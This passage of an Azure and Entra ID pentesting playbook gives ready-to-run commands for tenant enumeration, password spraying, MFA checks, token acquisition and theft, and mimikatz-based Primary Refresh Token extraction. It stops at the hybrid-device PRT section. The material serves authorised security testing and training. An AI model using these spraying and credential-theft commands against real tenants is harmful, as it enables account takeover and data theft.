# Azure & Microsoft Entra ID Pentesting Playbook

**[← Back to Articles Catalog](../README.md)** · **[🦊 Fox Main Cheat Sheet](../../README.md)**

> [!NOTE]
> **Category:** `Cloud & CI/CD / Azure & Entra ID` · **Reading Time:** `~43 min`  
> **Topics:** `azure`, `entra-id`, `roadtools`, `aadinternals`, `graphrunner`, `prt`, `keyvault`, `intune`, `ad-connect`  
>
> Azure & Entra ID testing playbook: token & tenant enumeration, Conditional Access bypasses, Azure AD Connect credential extraction, Managed Identities, KeyVault, Microsoft Intune, Storage Blobs, Automation Runbooks, VMs, and Persistence.

---

## Overview

- [Azure AD - Enumerate](#azure-ad---enumerate)
- [Azure AD - Collectors](#azure-ad---collectors)
- [Azure AD - User Enumeration](#azure-ad---user-enumeration)
  - [Enumerate Tenant Informations](#enumerate-tenant-informations)
  - [Enumerate from a Guest Account](#enumerate-from-a-guest-account)
  - [Enumerate Emails](#enumerate-emails)
  - [Password Spraying](#password-spraying)
- [Azure Services Enumeration](#azure-services-enumeration)
  - [Enumerate Tenant Domains](#enumerate-tenant-domains)
  - [Enumerate Azure Subdomains](#enumerate-azure-subdomains)
  - [Enumerate Services](#enumerate-services)
- [Multi Factor Authentication](#multi-factor-authentication)
- [References](#references)
- [Azure AD - Access and Tokens](#azure-ad---access-and-tokens)
- [Connection](#connection)
  - [az cli](#az-cli)
  - [Azure AD Powershell](#azure-ad-powershell)
  - [Az Powershell](#az-powershell)
  - [Microsoft Graph Powershell](#microsoft-graph-powershell)
  - [External HTTP API](#external-http-api)
  - [Internal HTTP API](#internal-http-api)
- [Access Token](#access-token)
  - [Access Token Locations](#access-token-locations)
- [Refresh Token](#refresh-token)
  - [Get a Refresh Token from ESTSAuth Cookie](#get-a-refresh-token-from-estsauth-cookie)
  - [Get a Refresh Token from Office process](#get-a-refresh-token-from-office-process)
- [FOCI Refresh Token](#foci-refresh-token)
- [Primary Refresh Token](#primary-refresh-token)
  - [Extract PRT v1 - Pass-the-PRT](#extract-prt-v1---pass-the-prt)
  - [Extract PRT on Device with TPM](#extract-prt-on-device-with-tpm)
  - [Request a PRT using the Refresh Flow](#request-a-prt-using-the-refresh-flow)
  - [Request a PRT with Hybrid Device](#request-a-prt-with-hybrid-device)
  - [Upgrade Refresh Token to PRT](#upgrade-refresh-token-to-prt)
  - [Enriching a PRT with MFA claim](#enriching-a-prt-with-mfa-claim)
- [References](#references-1)
- [Azure AD - IAM](#azure-ad---iam)
- [Users](#users)
  - [Dynamic Group Membership](#dynamic-group-membership)
  - [Administrative Unit](#administrative-unit)
  - [Convert GUID to SID](#convert-guid-to-sid)
- [Devices](#devices)
  - [List Devices](#list-devices)
  - [Device State](#device-state)
  - [Join Devices](#join-devices)
  - [Register Devices](#register-devices)
  - [Windows Hello for Business](#windows-hello-for-business)
  - [Bitlocker Keys](#bitlocker-keys)
- [Service Principals](#service-principals)
- [Other](#other)
- [References](#references-2)
- [Azure AD - Conditional Access Policy](#azure-ad---conditional-access-policy)
- [Enumerate Conditional Access Policies](#enumerate-conditional-access-policies)
- [Bypassing CAP by faking device compliance](#bypassing-cap-by-faking-device-compliance)
  - [Intune Company Portal Client ID Bypass](#intune-company-portal-client-id-bypass)
  - [AAD Internals - Making your device compliant](#aad-internals---making-your-device-compliant)
- [Bypassing CAP with device.trustType](#bypassing-cap-with-devicetrusttype)
- [Bypassing CAP with user agent](#bypassing-cap-with-user-agent)
- [Bypassing CAP with location](#bypassing-cap-with-location)
- [References](#references-3)
- [Azure AD - AD Connect and Cloud Sync](#azure-ad---ad-connect-and-cloud-sync)
- [Password Hash Synchronization](#password-hash-synchronization)
- [Pass-Through Authentication](#pass-through-authentication)
- [Federation](#federation)
- [AD Connect - Credentials](#ad-connect---credentials)
- [AD Connect - DCSync with MSOL Account](#ad-connect---dcsync-with-msol-account)
- [AD Connect - Seamless Single Sign On Silver Ticket](#ad-connect---seamless-single-sign-on-silver-ticket)
- [References](#references-4)
- [Azure AD - Phishing](#azure-ad---phishing)
- [Illicit Consent Grant](#illicit-consent-grant)
  - [Register Application](#register-application)
  - [Configure Application](#configure-application)
  - [Setup 365-Stealer (Deprecated)](#setup-365-stealer-deprecated)
  - [Vajra](#vajra)
  - [Roadtx](#roadtx)
- [Device Code Phishing](#device-code-phishing)
- [Phishing with Evilginx2](#phishing-with-evilginx2)
  - [Internal Phishing - Power Platform](#internal-phishing---power-platform)
- [References](#references-5)
- [Azure Services - KeyVault](#azure-services---keyvault)
- [Access Token](#access-token-1)
- [Query Secrets](#query-secrets)
- [References](#references-6)
- [Azure Services - Microsoft Intune](#azure-services---microsoft-intune)
- [Intunes Administration](#intunes-administration)
- [Intune Scripts](#intune-scripts)
- [LAPS](#laps)
- [References](#references-7)
- [Azure Services - Storage Blob](#azure-services---storage-blob)
- [Enumerate blobs](#enumerate-blobs)
- [List and download blobs](#list-and-download-blobs)
- [SAS URL](#sas-url)
- [References](#references-8)
- [Azure Services - Virtual Machine](#azure-services---virtual-machine)
- [RunCommand](#runcommand)
- [References](#references-9)
- [Azure Services - Runbook and Automation](#azure-services---runbook-and-automation)
- [Runbook](#runbook)
  - [List the Runbooks](#list-the-runbooks)
  - [Create a Runbook](#create-a-runbook)
- [Automation Account](#automation-account)
  - [List Automation Accounts](#list-automation-accounts)
  - [Get Automation Credentials](#get-automation-credentials)
  - [Persistence via Automation Accounts](#persistence-via-automation-accounts)
- [Desired State Configuration](#desired-state-configuration)
  - [List the DSC](#list-the-dsc)
  - [Export the configuration](#export-the-configuration)
- [References](#references-10)
- [Azure Services - Web Apps](#azure-services---web-apps)
- [List Web App](#list-web-app)
- [Execute Commands](#execute-commands)
- [SSH Connection](#ssh-connection)
- [Kudu](#kudu)
- [References](#references-11)
- [Azure Services - Container Registry](#azure-services---container-registry)
- [Enumerate](#enumerate)
- [References](#references-12)
- [Azure AD - Persistence](#azure-ad---persistence)
- [Add Secrets to Application](#add-secrets-to-application)
- [Add Service Principal](#add-service-principal)
- [Add User to Group](#add-user-to-group)
- [PowerShell Profile Backdoor Using KFM](#powershell-profile-backdoor-using-kfm)
- [References](#references-13)

---

## Azure AD - Enumerate

## Azure AD - Collectors

* [**Microsoft Portals**](https://msportals.io/) - Microsoft Administrator Sites
* [**dirkjanm/ROADTool**](https://github.com/dirkjanm/ROADtools) - A collection of Azure AD tools for offensive and defensive security purposes

    ```ps1
    roadrecon auth --access-token eyJ0eXA...
    roadrecon auth --prt-cookie <primary-refresh-token> -r msgraph -c "1950a258-227b-4e31-a9cf-717495945fc2"
    roadrecon gather
    roadrecon gui
    ```

* [**BloodHoundAD/AzureHound**](https://github.com/BloodHoundAD/AzureHound) - Azure Data Exporter for BloodHound

    ```ps1
    ./azurehound --refresh-token <refresh-token> list --tenant "<target-tenant-id>" -o output.json
    ./azurehound -u "<username>@contoso.onmicrosoft.com" -p "<password>" list groups --tenant "<tenant>.onmicrosoft.com"
    ./azurehound -j "<jwt>" list users --tenant "<tenant>.onmicrosoft.com"
    ```

* [**BloodHoundAD/BARK**](https://github.com/BloodHoundAD/BARK) - BloodHound Attack Research Kit

    ```ps1
    . .\BARK.ps1
    $MyRefreshTokenRequest = Get-AZRefreshTokenWithUsernamePassword -username "user@contoso.onmicrosoft.com" -password "MyVeryCoolPassword" -TenantID "contoso.onmicrosoft.com"
    $MyMSGraphToken = Get-MSGraphTokenWithRefreshToken -RefreshToken $MyRefreshTokenRequest.refresh_token -TenantID "contoso.onmicrosoft.com"
    $MyAADUsers = Get-AllAzureADUsers -Token $MyMSGraphToken.access_token -ShowProgress
    ```

* [**dafthack/GraphRunner**](https://github.com/dafthack/GraphRunner) - A Post-exploitation Toolset for Interacting with the Microsoft Graph API

    ```ps1
    Invoke-GraphRecon -Tokens $tokens -PermissionEnum
    Invoke-DumpCAPS -Tokens $tokens -ResolveGuids
    Invoke-DumpApps -Tokens $tokens
    Get-DynamicGroups -Tokens $tokens
    ```

* [**NetSPI/MicroBurst**](https://github.com/NetSPI/MicroBurst) - MicroBurst includes functions and scripts that support Azure Services discovery, weak configuration auditing, and post exploitation actions such as credential dumping

    ```powershell
    PS C:> Import-Module .\MicroBurst.psm1
    PS C:> Import-Module .\Get-AzureDomainInfo.ps1
    PS C:> Get-AzureDomainInfo -folder MicroBurst -Verbose
    ```

* [**hausec/PowerZure**](https://github.com/hausec/PowerZure) - PowerShell framework to assess Azure security

    ```powershell
    Import-Module .\Powerzure.psd1
    Set-Subscription -Id [idgoeshere]
    Get-AzureTarget
    Get-AzureInTuneScript
    Show-AzureKeyVaultContent -All
    ```

* [**silverhack/monkey365**](https://github.com/silverhack/monkey365) - Microsoft 365, Azure subscriptions and Microsoft Entra ID security configuration reviews.

    ```powershell
    Get-ChildItem -Recurse c:\monkey365 | Unblock-File
    Import-Module C:\temp\monkey365
    Get-Help Invoke-Monkey365
    Get-Help Invoke-Monkey365 -Examples
    Get-Help Invoke-Monkey365 -Detailed
    ```

* [**prowler-cloud/prowler**](https://github.com/prowler-cloud/prowler) - Prowler is an Open Source Security tool for AWS, Azure, GCP and Kubernetes to do security assessments, audits, incident response, compliance, continuous monitoring, hardening and forensics readiness. Includes CIS, NIST 800, NIST CSF, CISA, FedRAMP, PCI-DSS, GDPR, HIPAA, FFIEC, SOC2, GXP, Well-Architected Security, ENS and more
* [**projectdiscovery/nuclei-templates**](https://github.com/projectdiscovery/nuclei-templates/tree/main/cloud/azure) - Community curated list of templates for the nuclei engine to find security vulnerabilities.

    ```ps1
    nuclei -t ~/nuclei-templates/cloud/azure/ -code -v
    ```

* [**nccgroup/ScoutSuite**](https://github.com/nccgroup/ScoutSuite) - Multi-Cloud Security Auditing Tool
* [**Flangvik/TeamFiltration**](https://github.com/Flangvik/TeamFiltration) - TeamFiltration is a cross-platform framework for enumerating, spraying, exfiltrating, and backdooring O365 AAD accounts

    ```ps1
    TeamFiltration.exe --outpath  C:\Clients\2023\FooBar\TFOutput --config myCustomConfig.json --exfil --cookie-dump C:\\CookieData.txt --all
    TeamFiltration.exe --outpath  C:\Clients\2023\FooBar\TFOutput --config myCustomConfig.json --exfil --aad 
    TeamFiltration.exe --outpath  C:\Clients\2023\FooBar\TFOutput --config myCustomConfig.json --exfil --tokens C:\\OutputTokens.txt --onedrive --owa
    TeamFiltration.exe --outpath  C:\Clients\2023\FooBar\TFOutput --config myCustomConfig.json --exfil --teams --owa --owa-limit 5000
    TeamFiltration.exe --outpath  C:\Clients\2023\FooBar\TFOutput --config myCustomConfig.json --debug --exfil --onedrive
    TeamFiltration.exe --outpath  C:\Clients\2023\FooBar\TFOutput --config myCustomConfig.json --enum --validate-teams
    TeamFiltration.exe --outpath  C:\Clients\2023\FooBar\TFOutput --config myCustomConfig.json --enum --validate-msol --usernames C:\Clients\2021\FooBar\OSINT\Usernames.txt
    TeamFiltration.exe --outpath  C:\Clients\2023\FooBar\TFOutput --config myCustomConfig.json --backdoor
    TeamFiltration.exe --outpath  C:\Clients\2023\FooBar\TFOutput --config myCustomConfig.json --database
    ```

* [**Azure/StormSpotter**](https://github.com/Azure/Stormspotter) - :warning: This repository has not been updated recently - Azure Red Team tool for graphing Azure and Azure Active Directory objects
* [**nccgroup/Azucar**](https://github.com/nccgroup/azucar.git) - :warning: This repository has been archived - Azucar automatically gathers a variety of configuration data and analyses all data relating to a particular subscription in order to determine security risks.
* [**FSecureLABS/Azurite**](https://github.com/FSecureLABS/Azurite) - :warning: This repository has not been updated recently - Enumeration and reconnaissance activities in the Microsoft Azure Cloud.
* [**cyberark/SkyArk**](https://github.com/cyberark/SkyArk) - :warning: This repository has not been updated recently - Discover the most privileged users in the scanned Azure environment - including the Azure Shadow Admins.

## Azure AD - User Enumeration

### Enumerate Tenant Informations

* Federation with Azure AD or O365

    ```powershell
    Get-AADIntLoginInformation -UserName <USER>@<TENANT NAME>.onmicrosoft.com
    https://login.microsoftonline.com/getuserrealm.srf?login=<USER>@<DOMAIN>&xml=1
    https://login.microsoftonline.com/getuserrealm.srf?login=root@<TENANT NAME>.onmicrosoft.com&xml=1
    ```

* Get the Tenant ID

    ```powershell
    Get-AADIntTenantID -Domain <TENANT NAME>.onmicrosoft.com
    https://login.microsoftonline.com/<DOMAIN>/.well-known/openid-configuration
    https://login.microsoftonline.com/<TENANT NAME>.onmicrosoft.com/.well-known/openid-configuration
    ```

### Enumerate from a Guest Account

```ps1
powerpwn recon --tenant {tenantId} --cache-path {path}
powerpwn dump -tenant {tenantId} --cache-path {path}
powerpwn gui --cache-path {path}
```

### Enumerate Emails

> By default, O365 has a lockout policy of 10 tries, and it will lock out an account for one (1) minute.

* Validate email

    ```powershell
    PS> C:\Python27\python.exe C:\Tools\o365creeper\o365creeper.py -f C:\Tools\emails.txt -o C:\Tools\validemails.txt
    admin@<TENANT NAME>.onmicrosoft.com   - VALID
    root@<TENANT NAME>.onmicrosoft.com    - INVALID
    test@<TENANT NAME>.onmicrosoft.com    - VALID
    contact@<TENANT NAME>.onmicrosoft.com - INVALID
    ```

* Extract email lists with a valid credentials : [nyxgeek/o365recon](https://github.com/nyxgeek/o365recon)

    ```powershell
    Install-Module MSOnline
    Install-Module AzureAD
    .\o365recon.ps1 -azure
    ```

### Password Spraying

The default lockout policy tolerates 10 failed attempts, then lock out an account for 60 seconds.

* [dafthack/MSOLSpray](https://github.com/dafthack/MSOLSpray)

    ```powershell
    PS> . C:\Tools\MSOLSpray\MSOLSpray.ps1
    PS> Invoke-MSOLSpray -UserList C:\Tools\validemails.txt -Password <PASSWORD> -Verbose
    PS> Invoke-MSOLSpray -UserList .\userlist.txt -Password Winter2020
    PS> Invoke-MSOLSpray -UserList .\users.txt -Password d0ntSprayme!
    ```

* [0xZDH/o365spray](https://github.com/0xZDH/o365spray)

    ```powershell
    o365spray --spray -U usernames.txt -P passwords.txt --count 2 --lockout 5 --domain test.com
    ```

* [Flangvik/TeamFiltration](https://github.com/Flangvik/TeamFiltration)

    ```powershell
    TeamFiltration.exe --outpath  C:\Clients\2023\FooBar\TFOutput --config myCustomConfig.json --spray --sleep-min 120 --sleep-max 200 --push --shuffle-users --shuffle-regions
    TeamFiltration.exe --outpath  C:\Clients\2023\FooBar\TFOutput --config myCustomConfig.json --spray --push-locked --months-only --exclude C:\Clients\2021\FooBar\Exclude_Emails.txt
    TeamFiltration.exe --outpath  C:\Clients\2023\FooBar\TFOutput --config myCustomConfig.json --spray --passwords C:\Clients\2021\FooBar\Generic\Passwords.txt --time-window 13:00-22:00
    ```

## Azure Services Enumeration

### Enumerate Tenant Domains

Extract openly available information for the given tenant: [aadinternals.com/osint](https://aadinternals.com/osint/)

```ps1
Invoke-AADIntReconAsOutsider -DomainName <DOMAIN>
Invoke-AADIntReconAsOutsider -Domain "company.com" | Format-Table
Invoke-AADIntReconAsOutsider -UserName "user@company.com" | Format-Table
```

### Enumerate Azure Subdomains

```powershell
PS> . C:\Tools\MicroBurst\Misc\InvokeEnumerateAzureSubDomains.ps1
PS> Invoke-EnumerateAzureSubDomains -Base <TENANT NAME> -Verbose
Subdomain Service
--------- -------
<TENANT NAME>.mail.protection.outlook.com Email
<TENANT NAME>.onmicrosoft.com Microsoft Hosted Domain
```

### Enumerate Services

* Using Az Powershell module

    ```powershell
    # Enumerate resources
    PS Az> Get-AzResource

    # List all VM's the user has access to
    PS Az> Get-AzVM 

    # Get all webapps
    PS Az> Get-AzWebApp | ?{$_.Kind -notmatch "functionapp"}

    # Get all function apps
    PS Az> Get-AzFunctionApp

    # List all storage accounts
    PS Az> Get-AzStorageAccount

    # List all keyvaults
    PS Az> Get-AzKeyVault

    # Get all application objects registered using the current tenant
    PS AzureAD> Get-AzureADApplication -All $true

    # Enumerate role assignments
    PS Az> Get-AzRoleAssignment -Scope /subscriptions/<SUBSCRIPTION-ID>/resourceGroups/RESEARCH/providers/Microsoft.Compute/virtualMachines/<VM-NAME>
    PS Az> Get-AzRoleAssignment -SignInName test@<TENANT NAME>.onmicrosoft.com

    # Check AppID Alternative Names/Display Name 
    PS AzureAD> Get-AzureADServicePrincipal -All $True | ?{$_.AppId -eq "<APP-ID>"} | fl
    ```

* Using az cli

    ```powershell
    PS> az vm list
    PS> az vm list --query "[].[name]" -o table
    PS> az webapp list
    PS> az functionapp list --query "[].[name]" -o table
    PS> az storage account list
    PS> az keyvault list
    ```

## Multi Factor Authentication

* [dafthack/MFASweep](https://github.com/dafthack/MFASweep) - A tool for checking if MFA is enabled on multiple Microsoft Services

```ps1
Import-Module .\MFASweep.ps1
Invoke-MFASweep -Username targetuser@targetdomain.com -Password Winter2020
Invoke-MFASweep -Username targetuser@targetdomain.com -Password Winter2020 -Recon -IncludeADFS
```

## References

* [Bypassing conditional access by faking device compliance - @DrAzureAD - September 06, 2020](https://o365blog.com/post/mdm/)
* [CARTP-cheatsheet - Azure AD cheatsheet for the CARTP course](https://github.com/0xJs/CARTP-cheatsheet/blob/main/Authenticated-enumeration.md)
* [Attacking Azure/Azure AD and introducing Powerzure - SpecterOps - Ryan Hausknecht - Jan 28, 2020](https://posts.specterops.io/attacking-azure-azure-ad-and-introducing-powerzure-ca70b330511a)
* [Training - Attacking and Defending Azure Lab - Altered Security](https://www.alteredsecurity.com/azureadlab)
* [Azure Config Review - Nuclei Templates v10.0.0 - Prince Chaddha - Sep 12, 2024](https://blog.projectdiscovery.io/azure-config-review-with-nuclei/)

---

## Azure AD - Access and Tokens

## Connection

When you authenticate to the Microsoft Graph API in PowerShell/CLI, you will be using an application from a Microsoft's tenant.

* [Microsoft Applications ID](https://learn.microsoft.com/fr-fr/troubleshoot/azure/active-directory/verify-first-party-apps-sign-in)
* [Entra ID First Party Apps & Scope Browser](https://entrascopes.com/)

| Name                       | Application ID                       |
|----------------------------|--------------------------------------|
| Microsoft Azure PowerShell | 1950a258-227b-4e31-a9cf-717495945fc2 |
| Microsoft Azure CLI        | 04b07795-8ddb-461a-bbee-02f9e1bf7b46 |
| Portail Azure              | c44b4083-3bb0-49c1-b47d-974e53cbdf3c |

After a successfull authentication, you will get an access token.

### az cli

* Login with credentials

    ```ps1
    az login -u <username> -p <password>
    az login --service-principal -u <app-id> -p <password> --tenant <tenant-id>
    ```

* Get token

    ```ps1
    az account get-access-token
    az account get-access-token --resource-type aad-graph
    ```

Whoami equivalent: `az ad signed-in-user show`

### Azure AD Powershell

* Login with credentials

    ```ps1
    $passwd = ConvertTo-SecureString "<PASSWORD>" -AsPlainText -Force
    $creds = New-Object System.Management.Automation.PSCredential("test@<TENANT NAME>.onmicrosoft.com", $passwd)
    Connect-AzureAD -Credential $creds
    ```

### Az Powershell

* Login with credentials

    ```ps1
    $passwd = ConvertTo-SecureString "<PASSWORD>" -AsPlainText -Force
    $creds = New-Object System.Management.Automation.PSCredential ("<USERNAME>@<TENANT NAME>.onmicrosoft.com", $passwd)
    Connect-AzAccount -Credential $creds
    ```

* Login with service principal secret

    ```ps1
    $password = ConvertTo-SecureString '<SECRET>' -AsPlainText -Force
    $creds = New-Object System.Management.Automation.PSCredential('<APP-ID>', $password)
    Connect-AzAccount -ServicePrincipal -Credential $creds -Tenant 29sd87e56-a192-a934-bca3-0398471ab4e7d

    ```

* Get token

    ```ps1
    (Get-AzAccessToken -ResourceUrl https://graph.microsoft.com).Token
    Get-AzAccessToken -ResourceTypeName MSGraph
    ```

### Microsoft Graph Powershell

* Login with credentials

    ```ps1
    Connect-MgGraph
    Connect-MgGraph -Scopes "User.Read.All", "Group.ReadWrite.All"
    ```

* Login with device code flow

    ```ps1
    Connect-MgGraph -Scopes "User.Read.All", "Group.ReadWrite.All" -UseDeviceAuthentication
    ```

Whoami equivalent: `Get-MgContext`

### External HTTP API

* Login with credentials

    ```ps1
    # TODO
    ```

#### Device Code

Request a device code

```ps1
$body = @{
    "client_id" =     "1950a258-227b-4e31-a9cf-717495945fc2"
    "resource" =      "https://graph.microsoft.com"
}
$UserAgent = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Safari/537.36"
$Headers=@{}
$Headers["User-Agent"] = $UserAgent
$authResponse = Invoke-RestMethod `
    -UseBasicParsing `
    -Method Post `
    -Uri "https://login.microsoftonline.com/common/oauth2/devicecode?api-version=1.0" `
    -Headers $Headers `
    -Body $body
$authResponse
```

Go to device login [microsoft.com/devicelogin](https://login.microsoftonline.com/common/oauth2/deviceauth) and input the device code. Then ask for an access token.

```ps1
$body=@{
    "client_id" =  "1950a258-227b-4e31-a9cf-717495945fc2"
    "grant_type" = "urn:ietf:params:oauth:grant-type:device_code"
    "code" =       $authResponse.device_code
}
$Tokens = Invoke-RestMethod `
    -UseBasicParsing `
    -Method Post `
    -Uri "https://login.microsoftonline.com/Common/oauth2/token?api-version=1.0" `
    -Headers $Headers `
    -Body $body
$Tokens
```

#### Service Principal

* Request an access token using a **service principal password**

    ```ps1
    curl --location --request POST 'https://login.microsoftonline.com/<tenant-name>/oauth2/v2.0/token' \
    --header 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode 'client_id=<client-id>' \
    --data-urlencode 'scope=https://graph.microsoft.com/.default' \
    --data-urlencode 'client_secret=<client-secret>' \
    --data-urlencode 'grant_type=client_credentials'
    ```

#### App Secret

An App Secret (also called a client secret) is a string used for securing communication between an application and Azure Active Directory (Azure AD). It is a credential that the application uses along with its client ID to authenticate itself when accessing Azure resources, such as APIs or other services, on behalf of a user or a system.

```ps1
$appid = '<app-id>'
$tenantid = '<tenant-id>'
$secret = '<app-secret>'
 
$body =  @{
    Grant_Type    = "client_credentials"
    Scope         = "https://graph.microsoft.com/.default"
    Client_Id     = $appid
    Client_Secret = $secret
}
 
$connection = Invoke-RestMethod `
    -Uri https://login.microsoftonline.com/$tenantid/oauth2/v2.0/token `
    -Method POST `
    -Body $body

Connect-MgGraph -AccessToken $connection.access_token
```

### Internal HTTP API

> **MSI_ENDPOINT** is an alias for **IDENTITY_ENDPOINT**, and **MSI_SECRET** is an alias for **IDENTITY_HEADER**.

Find `IDENTITY_HEADER` and `IDENTITY_ENDPOINT` from the environment variables: `env`

Most of the time, you want a token for one of these resources:

* <https://graph.microsoft.com>
* <https://management.azure.com>
* <https://storage.azure.com>
* <https://vault.azure.net>

* PowerShell

    ```ps1
    curl "$IDENTITY_ENDPOINT?resource=https://management.azure.com&api-version=2017-09-01" -H secret:$IDENTITY_HEADER
    curl "$IDENTITY_ENDPOINT?resource=https://vault.azure.net&api-version=2017-09-01" -H secret:$IDENTITY_HEADER
    ```

* Azure Function (Python)

    ```py
    import logging, os
    import azure.functions as func

    def main(req: func.HttpRequest) -> func.HttpResponse:
        logging.info('Python HTTP trigger function processed a request.')
        IDENTITY_ENDPOINT = os.environ['IDENTITY_ENDPOINT']
        IDENTITY_HEADER = os.environ['IDENTITY_HEADER']
        cmd = 'curl "%s?resource=https://management.azure.com&apiversion=2017-09-01" -H secret:%s' % (IDENTITY_ENDPOINT, IDENTITY_HEADER)
        val = os.popen(cmd).read()
        return func.HttpResponse(val, status_code=200)
    ```

## Access Token

An access token is a type of security token issued by Azure Active Directory (Azure AD) that grants a user or application permission to access resources. These resources could be anything from APIs, web applications, data stored in Azure, or other services that are integrated with Azure AD for authentication and authorization.

Decode access tokens: [jwt.ms](https://jwt.ms/)

* Use the access token with **MgGraph**

    ```ps1
    # use the jwt
    $token = "eyJ0eXAiO..."
    $secure = $token | ConvertTo-SecureString -AsPlainText -Force
    Connect-MgGraph -AccessToken $secure
    ```

* Use the access token with **AzureAD**

    ```powershell
    Connect-AzureAD -AadAccessToken <access-token> -TenantId <tenant-id> -AccountId <account-id>
    ```

* Use the access token with **Az Powershell**

    ```powershell
    Connect-AzAccount -AccessToken <access-token> -AccountId <account-id>
    Connect-AzAccount -AccessToken <access-token> -GraphAccessToken <graph-access-token> -AccountId <account-id>
    ```

* Use the access token with the **API**

    ```powershell
    $Token = 'eyJ0eX..'
    $URI = 'https://management.azure.com/subscriptions?api-version=2020-01-01'
    # $URI = 'https://graph.microsoft.com/v1.0/applications'
    $RequestParams = @{
        Method = 'GET'
        Uri = $URI
        Headers = @{
            'Authorization' = "Bearer $Token"
        }
    }
    (Invoke-RestMethod @RequestParams).value 
    ```

### Access Token Locations

Tokens are stored by default on the disk in you use **Azure Cloud Shell**. They canbe extracted by dumping the content of the storage account.

* az cli
    * az cli stores access tokens in clear text in **accessTokens.json** in the directory `C:\Users\<username>\.Azure`
    * azureProfile.json in the same directory contains information about subscriptions.

* Az PowerShell
    * Az PowerShell stores access tokens in clear text in **TokenCache.dat** in the directory `C:\Users\<username>\.Azure`
    * It also stores **ServicePrincipalSecret** in clear-text in **AzureRmContext.json**
    * Users can save tokens using `Save-AzContext`

## Refresh Token

* Requesting a token using credentials

    ```ps1
    TODO
    ```

### Get a Refresh Token from ESTSAuth Cookie

`ESTSAuthPersistent` is only useful when a CA policy actually grants a persistent session. Otherwise, you should use `ESTSAuth`.

```ps1
TokenTacticsV2> Get-AzureTokenFromESTSCookie -ESTSAuthCookie "0.AS8"
TokenTacticsV2> Get-AzureTokenFromESTSCookie -Client MSTeams -ESTSAuthCookie "0.AbcAp.."
```

### Get a Refresh Token from Office process

* [trustedsec/CS-Remote-OPs-BOF](https://github.com/trustedsec/CS-Remote-OPs-BOF)

```ps1
load bofloader
execute_bof /opt/CS-Remote-OPs-BOF/Remote/office_tokens/office_tokens.x64.o --format-string i  7324
```

## FOCI Refresh Token

Family of client ids (FOCI) allows applications registered with Azure AD to share tokens, minimizing the need for separate authentications when a user accesses multiple applications that are part of the same "family."

* [secureworks/family-of-client-ids-research/](https://github.com/secureworks/family-of-client-ids-research/blob/main/scope-map.txt) - Research into Undocumented Behavior of Azure AD Refresh Tokens

**Generate tokens**

```ps1
roadtx gettokens --refresh-token <refresh-token> -c <foci-id> -r https://graph.microsoft.com 
roadtx gettokens --refresh-token <refresh-token> -c 04b07795-8ddb-461a-bbee-02f9e1bf7b46
```

```ps1
scope               resource                                client                              
.default            04b07795-8ddb-461a-bbee-02f9e1bf7b46    04b07795-8ddb-461a-bbee-02f9e1bf7b46
                    1950a258-227b-4e31-a9cf-717495945fc2    1950a258-227b-4e31-a9cf-717495945fc2
                    https://graph.microsoft.com             00b41c95-dab0-4487-9791-b9d2c32c80f2
                                                            04b07795-8ddb-461a-bbee-02f9e1bf7b46
                    https://graph.windows.net               00b41c95-dab0-4487-9791-b9d2c32c80f2
                                                            04b07795-8ddb-461a-bbee-02f9e1bf7b46
                    https://outlook.office.com              00b41c95-dab0-4487-9791-b9d2c32c80f2
                                                            04b07795-8ddb-461a-bbee-02f9e1bf7b46
Files.Read.All      d3590ed6-52b3-4102-aeff-aad2292ab01c    d3590ed6-52b3-4102-aeff-aad2292ab01c
                    https://graph.microsoft.com             3590ed6-52b3-4102-aeff-aad2292ab01c
                    https://outlook.office.com              1fec8e78-bce4-4aaf-ab1b-5451cc387264
Mail.ReadWrite.All  https://graph.microsoft.com             00b41c95-dab0-4487-9791-b9d2c32c80f2
                    https://outlook.office.com              00b41c95-dab0-4487-9791-b9d2c32c80f2
                    https://outlook.office365.com           00b41c95-dab0-4487-9791-b9d2c32c80f2
```

## Primary Refresh Token

A Primary Refresh Token (PRT) is a key artifact in the authentication and identity management process in Microsoft's Azure AD (Azure Active Directory) environment. The PRT is primarily used for maintaining a seamless sign-in experience on devices.

:warning: A PRT is valid for 90 days and is continuously renewed as long as the device is in use. However, it's only valid for 14 days if the device is not in use.

* Use PRT token

    ```ps1
    roadtx browserprtauth --prt <prt-token> --prt-sessionkey <session-key>
    roadtx browserprtauth --prt roadtx.prt -url http://www.office.com
    ```

### Extract PRT v1 - Pass-the-PRT

MimiKatz (version 2.2.0 and above) can be used to attack (hybrid) Azure AD joined machines for lateral movement attacks via the Primary Refresh Token (PRT) which is used for Azure AD SSO (single sign-on).

* Use mimikatz to extract the PRT and session key

    ```ps1
    mimikatz # privilege::debug
    mimikatz # token::elevate
    mimikatz # sekurlsa::cloudap
    mimikatz # sekurlsa::dpapi
    mimikatz # dpapi::cloudapkd /keyvalue:<key-value> /unprotect
    mimikatz # dpapi::cloudapkd /context:<context> /derivedkey:<derived-key> /Prt:<prt>
    ```

* Use either roadtx or AADInternals to generate a new PRT token

    ```ps1
    roadtx browserprtauth --prt <prt> --prt-sessionkey <clear-key> --keep-open -url https://portal.azure.com

    PS> Import-Module C:\Tools\AADInternals\AADInternals.psd1
    PS AADInternals> $PRT_OF_USER = '...'
    PS AADInternals> while($PRT_OF_USER.Length % 4) {$PRT_OF_USER += "="}
    PS AADInternals> $PRT = [text.encoding]::UTF8.GetString([convert]::FromBase64String($PRT_OF_USER))
    PS AADInternals> $ClearKey = "XXYYZZ..."
    PS AADInternals> $SKey = [convert]::ToBase64String( [byte[]] ($ClearKey -replace '..', '0x$&,' -split ',' -ne ''))
    PS AADInternals> New-AADIntUserPRTToken -RefreshToken $PRT -SessionKey $SKey -GetNonce
    ```

### Extract PRT on Device with TPM

* No method known to date.

### Request a PRT using the Refresh Flow

* Request a nonce from AAD: `roadrecon auth --prt-init -t <tenant-id>`
* Use [dirkjanm/ROADtoken](https://github.com/dirkjanm/ROADtoken) or [wotwot563/aad_prt_bof](https://github.com/wotwot563/aad_prt_bof) to initiate a new PRT request.
* `roadrecon auth --prt-cookie <prt-cookie> --tokens-stdout --debug` or  `roadtx gettoken --prt-cookie <x-ms-refreshtokencredential>`
* Then browse to [login.microsoftonline.com](https://login.microsoftonline.com) with a cookie `x-ms-RefreshTokenCredential:<output-from-roadrecon>`

    ```powershell
    Name: x-ms-RefreshTokenCredential
    Value: <Signed JWT>
    HttpOnly: √
    ```

:warning: Mark the cookie with the flags `HTTPOnly` and `Secure`.

### Request a PRT with Hybrid Device

Requirements:

* ADDS user credentials
